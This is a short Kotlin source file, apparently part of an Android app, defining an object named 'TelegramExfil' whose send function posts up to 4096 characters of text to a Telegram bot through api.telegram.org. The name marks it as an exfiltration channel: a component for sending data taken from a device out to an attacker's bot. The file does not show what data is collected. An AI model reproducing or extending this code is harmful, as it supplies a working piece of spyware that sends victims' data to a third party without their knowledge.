package com.eltungtungsahur.com

import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder

object TelegramExfil {

    fun send(token: String, chatId: String, text: String) {
        // Limite do Telegram: 4096 chars por mensagem
        val truncated = text.take(4096)
        val encoded = URLEncoder.encode(truncated, "UTF-8")
        val url = URL(
            "https://api.telegram.org/bot$token/sendMessage" +
            "?chat_id=$chatId&text=$encoded&parse_mode=Markdown"
        )
        val conn = url.openConnection() as HttpURLConnection
        conn.connectTimeout = 10_000
        conn.readTimeout = 10_000
        try {
            conn.responseCode
        } finally {
            conn.disconnect()
        }
    }
}
